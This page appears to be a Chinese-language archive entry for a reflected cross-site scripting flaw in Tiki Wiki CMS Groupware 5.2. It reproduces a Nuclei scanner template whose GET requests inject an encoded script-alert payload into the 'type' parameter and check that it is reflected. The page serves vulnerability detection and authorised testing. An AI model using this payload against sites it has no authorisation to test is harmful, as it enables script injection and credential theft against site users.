---
title: 'tikiwiki-reflected-xss: Tiki Wiki CMS Groupware 5.2 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: tiki
product: Tiki Wiki CMS Groupware
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/tikiwiki-reflected-xss.yaml
biupoc_url: https://poc.biu.life/ti/rjNPvWYkMYmHeibf0JfDxRhXJ9DXG1L0dMHJWRW5tkBE51__qwzX0NdlYsjLzoWIP30q0fAmAsLDqI7zjz5Eqp3-ibtb3argMI7jEr8JT6VBwlr5XjqB-pcjnN2O
references:
- https://www.cvedetails.com/cve/CVE-2010-4240/
- https://www.exploit-db.com/exploits/15174
- https://dl.packetstormsecurity.net/1009-exploits/tikiwiki52-xss.txt
- https://www.openwall.com/lists/oss-security/2010/11/22/9
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
- https://s4e.io/tools/tiki-wiki-cms-groupware-reflected-cross-site-scripting-scanner
- https://www.sentinelone.com/vulnerability-database/cve-2024-46879/
---

# tikiwiki-reflected-xss: Tiki Wiki CMS Groupware 5.2 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rjNPvWYkMYmHeibf0JfDxRhXJ9DXG1L0dMHJWRW5tkBE51__qwzX0NdlYsjLzoWIP30q0fAmAsLDqI7zjz5Eqp3-ibtb3argMI7jEr8JT6VBwlr5XjqB-pcjnN2O) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tiki Wiki CMS Groupware
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tiki Wiki CMS Groupware 5.2 contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: tikiwiki-reflected-xss

info:
  name: Tiki Wiki CMS Groupware 5.2 - Cross-Site Scripting
  author: madrobot
  severity: high
  description: Tiki Wiki CMS Groupware 5.2 contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://packetstormsecurity.com/files/94255/Tiki-Wiki-CMS-Groupware-5.2-Cross-Site-Scripting.html
    - https://www.exploit-db.com/exploits/15174
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 2
  tags: packetstorm,edb,xss,tikiwiki,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/tiki-5.2/tiki-edit_wiki_section.php?type=%22%3E%3Cscript%3Ealert(31337)%3C/script%3E"
      - "{{BaseURL}}/tiki-edit_wiki_section.php?type=%22%3E%3Cscript%3Ealert(31337)%3C/script%3E"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "<script>alert(31337)</script>"
        part: body

      - type: word
        words:
          - "text/html"
        part: header
# digest: 490a0046304402200df8dd34b52241c9b33c5941759c98b8cbd3c82532f365677e0887e2133ec26c0220122aa415b6833206d14d20001f2e1492725b8dcff5d1fefdbc210da34965baaa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tikiwiki-reflected-xss-tiki-wiki-cms-groupware-5-2-cross-site-scripting.yaml`](../../pocs/2025/2025_tikiwiki-reflected-xss-tiki-wiki-cms-groupware-5-2-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/tikiwiki-reflected-xss.yaml
- https://www.cvedetails.com/cve/CVE-2010-4240/
- https://www.exploit-db.com/exploits/15174
- https://dl.packetstormsecurity.net/1009-exploits/tikiwiki52-xss.txt
- https://www.openwall.com/lists/oss-security/2010/11/22/9
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
- https://s4e.io/tools/tiki-wiki-cms-groupware-reflected-cross-site-scripting-scanner
- https://www.sentinelone.com/vulnerability-database/cve-2024-46879/
